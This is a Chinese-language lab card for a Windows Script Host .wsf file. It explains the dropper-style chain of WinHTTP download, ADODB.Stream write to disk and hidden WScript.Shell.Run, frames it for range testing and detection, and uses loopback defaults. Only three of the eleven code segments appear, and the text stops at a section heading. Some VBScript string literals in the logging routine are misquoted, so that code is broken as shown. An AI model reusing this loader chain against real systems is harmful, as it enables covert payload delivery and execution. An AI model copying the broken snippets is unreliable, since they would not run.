# VBScript/JScript 脚本宿主 COM 加载（R-C2X-174）

语言/运行时：VBScript/JScript（WSH 5.8，单文件 `.wsf` 作业；宿主 `cscript.exe` / `wscript.exe`） ｜ 平台与架构：Windows 10/11 x64（含 32 位 `SysWOW64\cscript.exe` 回退路径） ｜ 依赖与版本：Windows Script Host 5.8（系统内置）、`WScript.Shell`、`ADODB.Stream`、`WinHttp.WinHttpRequest.5.1`、`Scripting.FileSystemObject`、`Scripting.Dictionary` ｜ 前提与权限：WSH 未被组策略禁用、COM 组件已注册且仅访问回环自建测试服务；无需管理员 ｜ 动作：宿主 `cscript.exe //nologo //B <SCRIPT_FILE>` / `wscript.exe //B <SCRIPT_FILE>` → VBScript `CreateObject("WScript.Shell").Run "<COMMAND>", 0, False`、`CreateObject("ADODB.Stream")` 的 `Type=1 → Open → Write <BYTES> → SaveToFile "<OUT_FILE>", 2 → Close`、`CreateObject("WinHttp.WinHttpRequest.5.1")` 的 `Open "GET", "<PAYLOAD_URL>", False → Send → ResponseBody`；JScript `new ActiveXObject("WScript.Shell")` 与 `WScript.CreateObject("ADODB.Stream")`；`//E:vbscript` / `//E:jscript` 强制引擎；失败分支 `0x800A01AD` 与 64/32 位 COM 不匹配改用 `SysWOW64\cscript.exe` ｜ 占位符：`<SCRIPT_FILE>`、`<PAYLOAD_URL>`、`<COMMAND>`、`<OUT_FILE>`、`<CONFIG_FILE>`、`<LOG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-174，用**一个可执行的 WSF（Windows Script File）单文件** `脚本宿主COM加载.wsf`（UTF-8 无 BOM）说明 Windows Script Host 如何加载 VBScript 与 JScript，并通过内置 COM 对象完成「同步 HTTP 取字节 → `ADODB.Stream` 二进制写盘 → `WScript.Shell` 隐藏启动子进程」这一常见加载链。同一 `<job>` 内用 `<script language="JScript">` 提供 JScript 等价的 `new ActiveXObject("WScript.Shell")` 与 `WScript.CreateObject("ADODB.Stream")` 实现，用 `<script language="VBScript">` 提供主链与 `CreateObject(...)` 实现；两者共享同一 WSH 作业，由 `--engine vbscript|jscript` 选择执行哪条链。

用途是防守方与学习者在隔离靶场里复现该机制的**运行条件与可观测面**：核对 `cscript.exe`/`wscript.exe` 命令行与 `//B`、`//nologo`、`//E:*` 参数形态，观察隐藏进程（`Run "<COMMAND>", 0, False` 的窗口样式 `0` 与异步 `False`）、二进制落盘（`SaveToFile ..., 2` 覆盖写）和 WinHTTP 同步下载（`Open ..., False`）分别对应的 Sysmon 1/11/3/22 与 AMSI 观测点。全部示例只使用 `127.0.0.1` 回环、自建测试服务、占位符路径与无害测试命令（`cmd.exe /c exit /b 0`），不写真实域名、公网 IP、令牌、密钥或外部服务地址；不实现持久化、凭据窃取、代码混淆或真实恶意载荷。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡为静态撰写与文档核对，**未在本机运行宿主、未启动测试服务、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **宿主选择与引擎强制开关**。`cscript.exe //nologo //B <SCRIPT_FILE>` 把 `WScript.Echo` 与错误信息输出到控制台，`wscript.exe //B <SCRIPT_FILE>` 无控制台（`//B` 批处理模式抑制所有弹窗与脚本错误对话框，出错时直接以非零码结束）。`//E:vbscript` 与 `//E:jscript` 用于**强制指定脚本引擎**，典型场景是脚本文件无扩展名或改名为 `.txt`、`.dat` 时仍需按 VBScript/JScript 解析；对 `.wsf` 文件，引擎由每个 `<script language="...">` 声明决定，不依赖扩展名与 `//E:`，因此本卡标准命令为 `cscript.exe //nologo //B 脚本宿主COM加载.wsf --selftest`。同一 `<job>` 内 JScript 与 VBScript 通过 `CSKF_*` 全局函数交换**标量**（字符串、数字），不要把 VBScript 的 `ResponseBody` 字节 SAFEARRAY 直接跨引擎传递。
2. **`WScript.Shell.Run` 的窗口样式与返回值**。`sh.Run "<COMMAND>", 0, False` 的三个参数依次为命令、窗口样式（`0` 隐藏窗口）、是否等待返回（`False` 异步）。**易错点**：`bWaitOnReturn=False` 时 `Run` 立即返回 `0`，这个 `0` 只表示“已成功提交创建”，**不是子进程的退出码**；不能据此判断 `<COMMAND>` 执行成功，只能在 Sysmon 1 / 安全日志 4688 中按 `ParentImage` 关联子进程。窗口样式 `0` 使子进程无可见窗口，但不会绕过进程创建审计。
3. **`ADODB.Stream` 二进制写盘顺序与覆盖语义**。`st.Type = 1`（`adTypeBinary`）必须在 `st.Open` 之前设置；`st.Write <BYTES>` 要求参数为 `VT_ARRAY|VT_UI1` 的字节数组，WinHTTP 的 `ResponseBody` 正好是该类型，可直接传入；`st.SaveToFile "<OUT_FILE>", 2` 中 `2` 为 `adSaveCreateOverWrite`（目标已存在则覆盖，不存在则创建），`1` 为不覆盖。写完必须 `st.Close` 并 `Set st = Nothing` 释放 COM 引用；JScript 侧示例用 `Type = 2`（文本模式）写 ASCII 测试文本，避免 JScript 5.8 手工构造 `VBArray` 字节数组，同时保留 `WScript.CreateObject("ADODB.Stream")` 这一加载形式。
4. **WinHTTP 同步下载与错误码**。`CreateObject("WinHttp.WinHttpRequest.5.1")` 的 `Open "GET", "<PAYLOAD_URL>", False` 第三个参数 `False` 表示同步调用，`Send` 阻塞直到收到响应或超时；`ResponseBody` 返回原始字节数组，`Status` 为 HTTP 状态码。靶场自建服务未启动时典型 COM 错误为 `0x80072EFD`（无法连接）或 `0x80072EE2`（超时）；本卡将两者归为 `E_NET`/`E_TIMEOUT`（退出码 2），非 200 状态码归 `E_VERIFY`（退出码 3）。`<PAYLOAD_URL>` 仅接受 `http://`/`https://` 且主机为回环或私网，拒绝 `user:pass@`、查询串与片段，防止误连真实资产或泄漏凭据到日志。
5. **失败分支 `0x800A01AD` 与位数回退**。`CreateObject`/`new ActiveXObject` 返回 `0x800A01AD`（VBScript 运行期错误 429，ActiveX 组件无法创建对象）时，常见原因有三类：组策略关闭 WSH 或禁用 COM/ActiveX、目标 COM 组件未注册或被注销、以及 **64 位宿主加载仅在 32 位注册的 COM 组件**。x64 Windows 上 `%SystemRoot%\System32\cscript.exe` 是 64 位，而 `%SystemRoot%\SysWOW64\cscript.exe` 是 32 位；出现位数不匹配时用 32 位宿主重跑：`"%SystemRoot%\SysWOW64\cscript.exe" //nologo //B 脚本宿主COM加载.wsf`。本卡检测 `%PROCESSOR_ARCHITECTURE%` 与 `%PROCESSOR_ARCHITEW6432%`，在 `0x800A01AD` 且为 64 位宿主时给出该提示，归类为 `E_PERM`（退出码 4）。
6. **VBScript 错误作用域与日志落点**。VBScript 的 `On Error Resume Next` **只在当前过程内有效**，进入被调用函数即失效，因此每个需要捕获 COM 错误的函数各自开启并在返回前 `On Error GoTo 0`；统一异常通过 `RaiseCard` 写入全局 `g_errCode`/`g_errShort`/`g_errDetail` 后 `Err.Raise`，由 `Main` 记一条 `fatal` JSONL 并 `WScript.Quit <0–4>`。WSH 没有标准 `stderr` 句柄（`WScript.StdErr` 仅在 `cscript.exe` 下可用），本卡按 D02 2.4 使用 `<LOG_FILE>` 以 ASCII 追加写 JSON Lines（纯 ASCII 即合法 UTF-8 无 BOM），`msg` 全英文短句、不含换行与配置原文。

## 配置、占位符与日志

本卡占位符只列需求行涉及项与 D02 2.4 中实际使用的项；`<SCRIPT_FILE>`、`<PAYLOAD_URL>`、`<COMMAND>`、`<OUT_FILE>` 按 D02 命名规则在卡内声明（跨卡复用前先登记 D02 第 2 节并同步术语表），其余四项取自 D02。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期默认宏（源文件 `Const`） | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<SCRIPT_FILE>`（本卡新增） | path，默认 `./脚本宿主COM加载.wsf`；长度 ≤260，相对路径基于当前工作目录 | `script_file` | `CSKF_SCRIPT_FILE` | `CSKF_SCRIPT_FILE_DEFAULT` | `--script` 或首个位置参数 | 传给 `cscript.exe`/`wscript.exe` 的脚本路径；`.wsf` 决定多语言引擎，`//E:*` 只用于单语言强制引擎场景 |
| `<PAYLOAD_URL>`（本卡新增） | url，默认 `http://127.0.0.1:8443/lab/payload.bin`；仅 `http://`/`https://`，长度 ≤512，主机限回环/私网，不含 userinfo、查询串与片段 | `payload_url` | `CSKF_PAYLOAD_URL` | `CSKF_PAYLOAD_URL_DEFAULT` | `--payload-url` | WinHTTP `Open "GET", "<PAYLOAD_URL>", False` 的同步拉取地址，必须指向自建测试服务 |
| `<COMMAND>`（本卡新增） | string，默认 `cmd.exe /c exit /b 0`；长度 1–1024，单行、不含换行 | `command` | `CSKF_COMMAND` | `CSKF_COMMAND_DEFAULT` | `--command` | `WScript.Shell.Run "<COMMAND>", 0, False` 的隐藏异步测试命令，仅无害本地命令 |
| `<OUT_FILE>`（本卡新增） | path，默认 `./out/lab_payload.bin`；长度 ≤260，禁止 `..` 越出工作目录，父目录不存在时创建 | `out_file` | `CSKF_OUT_FILE` | `CSKF_OUT_FILE_DEFAULT` | `--out-file` | `ADODB.Stream.SaveToFile "<OUT_FILE>", 2` 的二进制输出路径；不提交二进制产物 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容 |
| `<LOG_FILE>`（D02 2.4） | path，默认 `./cskf.jsonl`；JSON Lines UTF-8 无 BOM 追加写 | `log_file` | `CSKF_LOG_FILE` | `CSKF_LOG_FILE_DEFAULT` | `--log-file` | 本卡自产 JSONL 日志落点，仅当前用户可读写，用完删除 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤阈值，低于该级别不写 |

本卡自有程序选项（命令行专有）：`--engine vbscript|jscript`（默认 `vbscript`）、`--mode chain|local`（默认 `chain`；`local` 用确定性本地测试字节替代 HTTP 下载）、`--selftest`（只读配置与 COM 可用性探测，不下载、不写 `<OUT_FILE>`、不启动子进程）、`--help`。合并顺序固定为命令行 > `CSKF_*` 环境变量 > JSON 字段 > 源文件顶部 `Const` 默认宏；默认配置文件不存在时跳过文件层并记 WARN，显式 `--config`/`CSKF_CONFIG` 不存在退出 1（`E_ARG`），读取被拒退出 4（`E_PERM`）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB 退出 3（`E_JSON`）；JSON 字段类型不是字符串退出 3（`E_VERIFY`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验）：

```json
{
  "script_file": "./脚本宿主COM加载.wsf",
  "payload_url": "http://127.0.0.1:8443/lab/payload.bin",
  "out_file": "./out/lab_payload.bin",
  "command": "cmd.exe /c exit /b 0",
  "log_file": "./cskf.jsonl",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场临时目录使用；`payload_url` 指向本机自建测试服务，不含真实令牌与主机信息；JSON 不支持注释、尾随逗号与 `NaN`/`Infinity`（RFC 8259），测试后删除配置文件。
检测/噪声：读取配置本身不改变系统状态；`config.loaded` 只记录合并后的引擎、模式、日志级别与是否加载了 JSON，不打印配置原文、`<COMMAND>` 全文或响应字节。

`stderr` 不可用时按 D02 2.4 写入 `<LOG_FILE>`（JSON Lines，固定字段 `ts`、`level`、`component`（固定 `wshcom`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`remote_addr`、`bytes`、`duration_ms`）。事件名：`config.loaded`、`config.default_missing`、`config.unknown_field`、`host.info`、`com.probe`、`http.get`、`stream.save`、`shell.run`、`jscript.chain`、`selftest.ok`、`chain.ok`、`fatal`；这些是脚本自产日志，不是 Sysmon/ETW 遥测。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"wshcom","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: engine=vbscript mode=chain log_level=INFO json_loaded=true"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"wshcom","event":"http.get","session_id":"","task_id":"","rc":0,"msg":"WinHTTP GET ok: status=200","remote_addr":"127.0.0.1:8443","bytes":64,"duration_ms":12}
{"ts":"2026-12-23T08:00:00.140Z","level":"INFO","component":"wshcom","event":"stream.save","session_id":"","task_id":"","rc":0,"msg":"ADODB.Stream binary save ok","bytes":64}
{"ts":"2026-12-23T08:00:00.145Z","level":"INFO","component":"wshcom","event":"shell.run","session_id":"","task_id":"","rc":0,"msg":"WScript.Shell.Run submitted (hidden, async); rc is not child exit code"}
{"ts":"2026-12-23T08:00:00.150Z","level":"INFO","component":"wshcom","event":"chain.ok","session_id":"","task_id":"","rc":0,"msg":"lab chain finished"}
```

条件：仅在已授权隔离靶场运行；`<LOG_FILE>` 由当前用户读写，用完删除且不提交入库；每行一个完整 JSON 对象，可用 `jq -c . cskf.jsonl` 校验；`DEBUG` 级别才输出 `host.info`，`com.probe` 为 `INFO`。
检测/噪声：日志为本程序自产记录，不能替代 Sysmon 1/3/11/22；`err` 只含 `E_*` 短码与简短原因，不打印令牌、响应字节、`<OUT_FILE>` 内容或绝对主机信息。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过；`chain` 或 `local` 模式下下载/本地字节准备、`ADODB.Stream` 写盘与 `WScript.Shell.Run` 全部完成 |
| 1 | `E_ARG` | 未知参数或缺值、`--engine`/`--mode`/`--log-level` 非枚举、`<PAYLOAD_URL>` 主机非回环/私网或含 userinfo/查询串、`<OUT_FILE>` 含 `..` 或超 260 字符、`<COMMAND>` 为空或超 1024 字符、`<SCRIPT_FILE>` 超 260 字符、显式 `<CONFIG_FILE>` 不存在 |
| 2 | `E_NET` / `E_TIMEOUT` | WinHTTP `Open`/`Send` 失败（`0x80072EFD` 连接失败、`0x80072EE2` 超时等）、HTTP 状态非 200、响应体为空 |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` | 配置 JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB（`E_JSON`）；JSON 字段类型非字符串、WSH 版本低于 5.8、响应体超 1 MiB（`E_FRAME`）、JScript 跨引擎自检失败（`E_VERIFY`） |
| 4 | `E_PERM` | `CreateObject`/`new ActiveXObject` 返回 `0x800A01AD`（ActiveX 组件被禁用、未注册或 64/32 位不匹配）；`SaveToFile` 写盘被拒；配置文件读取被拒 |

构建：无编译步骤，源文件保存为 `脚本宿主COM加载.wsf`（UTF-8 无 BOM），可用 Windows PowerShell 5.1 校验 XML 良构性：`powershell -NoProfile -Command "[xml](Get-Content -Raw -Encoding UTF8 '脚本宿主COM加载.wsf') | Out-Null; if ($?) { 'xml ok' }"`。

校验：`cscript.exe //nologo //B 脚本宿主COM加载.wsf --selftest`（只读合并配置、探测 WSH 版本与 JScript 跨引擎调用，不下载、不写 `<OUT_FILE>`、不启动子进程；期望 `stdout` 含 `selftest ok`、退出 0，`wscript.exe //B 脚本宿主COM加载.wsf --selftest` 等价；非法参数退出 1，JSON 非法退出 3，COM 被禁用退出 4）。

## 代码单元

源码按职责分为 11 段；各段按源码顺序拼合（去掉各块首行的 `脚本宿主COM加载.wsf 第 n/11 段` 标注注释）即得完整 `脚本宿主COM加载.wsf`：第 1 段为 JScript `<script>` 作业块，第 2–11 段连续构成同一个 VBScript `<script>` 块，第 11 段末尾闭合 `]]></script></job></package>`。

### 1. WSF 作业头与 JScript 等价 COM 链

本段给出 `.wsf` XML 头、`<job>` 与 JScript 脚本块，实现清单行要求的 `new ActiveXObject("WScript.Shell")` 与 `WScript.CreateObject("ADODB.Stream")`，并提供 `CSKF_UtcNow()` 供 VBScript 侧生成 RFC 3339 UTC 毫秒时间戳（JScript 5.8 无 `Date.prototype.toISOString`，故手工拼接）。JScript 侧写盘采用文本模式 `Type = 2` 写 ASCII 测试文本，避免 JScript 5.8 构造字节 SAFEARRAY；函数只接受与返回标量，便于 VBScript 跨引擎调用。

```xml
<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://schemas.microsoft.com/win/2001/04/so">
  <job id="CSKF-R-C2X-174">
    <script language="JScript"><![CDATA[
// 脚本宿主COM加载.wsf 第 1/11 段：WSF 作业头与 JScript 等价 COM 链
// JScript 引擎块：演示 new ActiveXObject("WScript.Shell") 与 WScript.CreateObject("ADODB.Stream")。
// 全部函数以标量入参/返回值暴露给同 job 的 VBScript 块；不使用 JScript 5.8 缺失的 JSON/ES5 方法。

// CSKF_UtcNow：返回 RFC 3339 UTC 毫秒时间戳（YYYY-MM-DDTHH:MM:SS.mmmZ）。
// 输入无；输出为字符串；JScript 5.8 没有 toISOString，故用 UTC getters 与补零拼接，无失败分支。
function CSKF_UtcNow() {
    var d = new Date();
    var y = String(d.getUTCFullYear());
    var mo = ("0" + String(d.getUTCMonth() + 1)).slice(-2);
    var da = ("0" + String(d.getUTCDate())).slice(-2);
    var h = ("0" + String(d.getUTCHours())).slice(-2);
    var mi = ("0" + String(d.getUTCMinutes())).slice(-2);
    var s = ("0" + String(d.getUTCSeconds())).slice(-2);
    var ms = ("00" + String(d.getUTCMilliseconds())).slice(-3);
    return y + "-" + mo + "-" + da + "T" + h + ":" + mi + ":" + s + "." + ms + "Z";
}

// CSKF_JsProbe：只读探测 JScript 引擎与 ActiveXObject 构造能力，供 --selftest 交叉引擎核对。
// 输入无；输出为单行 ASCII 描述字符串；CreateObject 失败时返回 "ActiveXUnavailable:0x..."，不抛跨引擎异常。
function CSKF_JsProbe() {
    try {
        // WScript.Engine 在 JScript 块中固定为 "JScript"，用于确认强制引擎与跨引擎调用生效
        var eng = String(WScript.Engine);
        // 仅实例化对象后立即释放，不调用 Open/SaveToFile，不产生磁盘写入
        var tmp = new ActiveXObject("ADODB.Stream");
        var state = tmp.State;
        // 未打开时 State=0(adStateClosed)，对已关闭流调用 Close 会抛 0x800A0E78
        if (state !== 0) { tmp.Close(); }
        tmp = null;
        return "engine=" + eng + ";ActiveXObject=ok;State=" + String(state);
    } catch (e) {
        // 错误号转 8 位十六进制；0x800A01AD 表示 ActiveX 组件被禁用或未注册/位数不符
        var num = ("00000000" + (e.number < 0 ? (e.number + 4294967296) : e.number).toString(16).toUpperCase()).slice(-8);
        return "ActiveXUnavailable:0x" + num;
    }
}

// CSKF_JsShellRun：JScript 版隐藏异步命令提交；入参 command 为无害测试命令字符串。
// 输出："ok" 表示 Run 已返回；失败抛带 0x........ 的 Error，由 VBScript 侧统一归类为 E_PERM(4)。
function CSKF_JsShellRun(command) {
    // WScript.CreateObject 与 new ActiveXObject 等价；此处用 new ActiveXObject 覆盖清单行写法
    var sh = new ActiveXObject("WScript.Shell");
    // 0=隐藏窗口，false=不等待子进程结束；返回 0 仅代表调用成功，不是子进程退出码
    var ignored = sh.Run(command, 0, false);
    sh = null;
    return "ok";
}

// CSKF_JsStreamWrite：JScript 版 WScript.CreateObject("ADODB.Stream") 文本写盘。
// 入参 path 为已校验的 <OUT_FILE>，text 为 ASCII 测试文本；输出写入字节数；失败抛 Error。
function CSKF_JsStreamWrite(path, text) {
    // 用 WScript.CreateObject 形式创建 COM 对象，对应清单行 JScript 变体
    var st = WScript.CreateObject("ADODB.Stream");
    // Type=2 为 adTypeText，配合 ascii 字符集写确定性测试文本，不涉及真实载荷
    st.Type = 2;
    st.Charset = "ascii";
    st.Open();
    // WriteText 写文本；adSaveCreateOverWrite(2) 覆盖或创建目标文件
    st.WriteText(text);
    st.SaveToFile(path, 2);
    st.Close();
    st = null;
    return text.length;
}
    ]]></script>
```

条件：见卡头前提；本段另需宿主按 `.wsf` 解析 `<script language="JScript">`，且 JScript 引擎版本为 WSH 5.8 自带（支持 `ActiveXObject`、`WScript.CreateObject`、UTC `Date` getters）；`CSKF_JsProbe` 只实例化对象不写盘。
检测/噪声：解析 JScript 块与 `CSKF_JsProbe` 会加载 `jscript.dll` 并瞬时创建 `ADODB.Stream` COM 对象（可能对应 Sysmon 7 模块加载与 COM 相关 ETW），**不产生** `<OUT_FILE>` 写入、WinHTTP 出站或子进程；`CSKF_JsShellRun`/`CSKF_JsStreamWrite` 仅在 `--engine jscript` 正式分支触发 Sysmon 1/11。

### 2. VBScript 常量、编译期默认宏与全局状态

本段以 `<script language="VBScript"><![CDATA[` 开启 VBScript 块，声明 `Option Explicit`、对应 D02 编译期默认宏的 `Const`、`g_err*` 受控错误状态与 `ErrHex`/`RaiseCard`。默认常量只含隔离靶场回环值与占位路径，真实运行值由命令行、`CSKF_*` 环境变量或 JSON 覆盖；`RaiseCard` 把 D02 退出码与 `E_*` 短码写入全局，供 `Main` 统一输出 `fatal` 日志。

```vb
' 脚本宿主COM加载.wsf 第 2/11 段：VBScript 常量、编译期默认宏与全局状态
Option Explicit
' D02 第 6 节编译期默认宏：仅隔离靶场回环/相对路径，不写真实地址、令牌或公网域名
Const CSKF_SCRIPT_FILE_DEFAULT = "./脚本宿主COM加载.wsf"
Const CSKF_PAYLOAD_URL_DEFAULT = "http://127.0.0.1:8443/lab/payload.bin"
Const CSKF_COMMAND_DEFAULT = "cmd.exe /c exit /b 0"
Const CSKF_OUT_FILE_DEFAULT = "./out/lab_payload.bin"
Const CSKF_LOG_FILE_DEFAULT = "./cskf.jsonl"
Const CSKF_LOG_LEVEL_DEFAULT = "INFO"
' 配置与响应上限：1 MiB 配置上限来自 D02 2.4；1 MiB 响应上限避免演示脚本读入大对象
Const MAX_CFG_BYTES = 1048576
Const MAX_RESP_BYTES = 1048576
Const MAX_PATH_LEN = 260
Const MAX_CMD_LEN = 1024
Const MAX_URL_LEN = 512
' 日志级别阈值：0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
Dim g_logLevel
Dim g_errCode, g_errShort, g_errDetail
Dim g_cfg, g_logFile, g_engine, g_mode

' ErrHex：把 Err.Number 规范化为 8 位大写十六进制字符串，便于与 0x800A01AD 等 COM 错误比对。
' 输入为 VBScript Long 错误号；输出不含 0x 前缀的 8 字符；无失败分支。
Function ErrHex(ByVal num)
    ErrHex = UCase(Right("00000000" & Hex(num), 8))
End Function

' RaiseCard：登记 D02 退出码/短码并触发可被 Main 捕获的 VBScript 运行期错误。
' 输入 code 取 0–4、shortCode 取 E_*、detail 为单行简短原因；无返回值，调用方立即退出当前过程。
Sub RaiseCard(ByVal code, ByVal shortCode, ByVal detail)
    g_errCode = code
    g_errShort = shortCode
    g_errDetail = detail
    Err.Raise vbObjectError + 513, "CSKF-WSH", shortCode & ": " & detail
End Sub

' LevelOf：把日志级别名映射为阈值数字；输入为已合并配置值，输出 -1 表示非法枚举。
Function LevelOf(ByVal name)
    Select Case name
        Case "DEBUG" : LevelOf = 0
        Case "INFO"  : LevelOf = 1
        Case "WARN"  : LevelOf = 2
        Case "ERROR" : LevelOf = 3
        Case Else    : LevelOf = -1
    End Select
End Function

' InitGlobals：初始化全局状态与配置字典，返回无；在任何配置解析前调用一次。
Sub InitGlobals()
    g_logLevel = 1
    g_errCode = 0
    g_errShort = "E_OK"
    g_errDetail = ""
    g_logFile = CSKF_LOG_FILE_DEFAULT
    g_engine = "vbscript"
    g_mode = "chain"
    Set g_cfg = CreateObject("Scripting.Dictionary")
End Sub
```

条件：见卡头前提；`Option Explicit` 须位于本 `<script>` 块首条可执行语句，所有变量先 `Dim` 后使用；常量只作回退默认，不直接作为对外部署值。
检测/噪声：无独立行为，随主流程（配置合并与错误上报）触发；本段仅静态声明与纯内存辅助，不创建 COM 对象、不写文件、不联网。

### 3. JSON Lines 日志、路径与主机信息辅助

本段实现 `JsonEscape`、`EmitLog`、`EnsureParentDir` 与 `HostInfo`。`EmitLog` 按 D02 2.4 固定字段拼单行 JSON Lines，用 `Scripting.FileSystemObject` 以 ASCII 追加写 `<LOG_FILE>`（内容全为 ASCII，故同时满足 UTF-8 无 BOM），不打印 `<COMMAND>` 全文、响应字节与绝对主机信息；`HostInfo` 读取 `WScript.FullName`/`Version`/`Engine` 与处理器架构环境变量，为 `0x800A01AD` 位数回退提供依据。

```vb
' 脚本宿主COM加载.wsf 第 3/11 段：JSON Lines 日志、路径与主机信息辅助
' JsonEscape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与 C0 控制字符，输出不含外层引号。
' 输入单行文本；输出转义后文本；不抛异常，超长截断由 EmitLog 负责。
Function JsonEscape(ByVal s)
    Dim out, i, ch, c, j
    out = ""
    For i = 1 To Len(s)
        ch = Mid(s, i, 1)
        c = AscW(ch)
        If ch = """" Or ch = "\" Then
            out = out & "\" & ch
        ElseIf c >= 32 And c < 127 Then
            out = out & ch
        ElseIf c >= 0 And c < 32 Then
            out = out & "\u" & Right("000" & LCase(Hex(c)), 4)
        Else
            ' 非 ASCII 字符统一转义为 \uXXXX，保证日志行纯 ASCII（即合法 UTF-8 无 BOM）
            If c < 0 Then c = c + 65536
            out = out & "\u" & Right("000" & LCase(Hex(c)), 4)
        End If
    Next
    JsonEscape = out
End Function

' EnsureParentDir：用 FileSystemObject 逐级创建 <OUT_FILE>/<LOG_FILE> 的父目录。
' 输入为路径字符串；无返回值；目录创建被拒时返回 False 让调用方按 E_PERM(4) 处理。
Function EnsureParentDir(ByVal path)
    Dim fso, parent, parts, cur, k, sep
    On Error Resume Next
    Set fso = CreateObject("Scripting.FileSystemObject")
    parent = fso.GetParentFolderName(fso.GetAbsolutePathName(path))
    If Err.Number <> 0 Then
        EnsureParentDir = False
        On Error GoTo 0
        Exit Function
    End If
    ' 绝对路径按 "\" 分段逐级创建，避免父目录缺失时 SaveToFile 直接失败
    sep = "\"
    parts = Split(parent, sep)
    cur = ""
    For k = 0 To UBound(parts)
        If Len(parts(k)) > 0 Then
            If k = 0 And Right(parts(k), 1) = ":" Then
                cur = parts(k)
            Else
                If Len(cur) > 0 Then cur = cur & sep
                cur = cur & parts(k)
                If Not fso.FolderExists(cur) Then fso.CreateFolder cur
                If Err.Number <> 0 Then
                    EnsureParentDir = False
                    On Error GoTo 0
                    Exit Function
                End If
            End If
        End If
    Next
    EnsureParentDir = True
    On Error GoTo 0
End Function

' EmitLog：输出 D02 第 4 节固定字段 JSON Lines 到 <LOG_FILE>；低于阈值或写失败不改退出码。
' 输入 level/event/rc/msg 与可选 err/bytes/remoteAddr/durationMs（-1 表示省略）；msg 截断到 256 字符并转义。
Sub EmitLog(ByVal level, ByVal eventName, ByVal rc, ByVal msg, ByVal errText, ByVal byteCount, ByVal remoteAddr, ByVal durationMs)
    Dim lvl, line, fso, ts, f
    lvl = LevelOf(level)
    If lvl < g_logLevel Then Exit Sub
    On Error Resume Next
    ts = CSKF_UtcNow()
    ' 固定字段每行必出：session_id/task_id 无上下文时写空串，不写 null 占位
    line = "{""ts"":""" & ts & """,""level"":""" & level & """,""component"":""wshcom""" & _
           ",""event"":""" & JsonEscape(eventName) & """,""session_id"":"""",""task_id"":""""" & _
           ",""rc":" & CStr(rc) & ",""msg"":""" & JsonEscape(Left(msg, 256)) & """"
    If Len(errText) > 0 Then line = line & ",""err"":""" & JsonEscape(Left(errText, 256)) & """"
    If Len(remoteAddr) > 0 Then line = line & ",""remote_addr"":""" & JsonEscape(Left(remoteAddr, 128)) & """"
    If byteCount >= 0 Then line = line & ",""bytes":" & CStr(byteCount)
    If durationMs >= 0 Then line = line & ",""duration_ms":" & CStr(durationMs)
    line = line & "}"
    ' ForAppending(8)、Create=True、TristateFalse(0)=ASCII；纯 ASCII 行即 UTF-8 无 BOM
    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not EnsureParentDir(g_logFile) Then
        On Error GoTo 0
        Exit Sub
    End If
    Set f = fso.OpenTextFile(fso.GetAbsolutePathName(g_logFile), 8, True, 0)
    f.WriteLine line
    f.Close
    On Error GoTo 0
End Sub

' HostInfo：返回宿主可执行名、WSH 版本与当前脚本引擎的单行 ASCII 摘要，供 DEBUG 与自检输出。
' 输入无；输出字符串；架构环境变量读取失败时返回空串，不影响主流程。
Function HostInfo()
    Dim sh, arch, wow64
    Set sh = CreateObject("WScript.Shell")
    arch = sh.ExpandEnvironmentStrings("%PROCESSOR_ARCHITECTURE%")
    wow64 = sh.ExpandEnvironmentStrings("%PROCESSOR_ARCHITEW6432%")
    Set sh = Nothing
    HostInfo = "host=" & LCase(Mid(WScript.FullName, InStrRev(WScript.FullName, "\") + 1)) & _
               ";wsh=" & WScript.Version & ";engine=" & WScript.Engine & _
               ";arch=" & arch & ";wow64=" & wow64
End Function
```

条件：见卡头前提；`<LOG_FILE>` 须位于当前用户可写目录，父目录由 `EnsureParentDir` 按需创建；`EmitLog` 在 `g_cfg` 初始化后才可调用。
检测/噪声：`EmitLog` 会创建/追加 `<LOG_FILE>`，触发文件创建/写入审计（如 Sysmon 11 或对象访问审计），并可能触发 AMSI 对 `.wsf` 内容的脚本扫描；日志内容不含令牌、响应字节与 `<COMMAND>` 全文。

### 4. 严格扁平 JSON 对象解析器（只读配置）

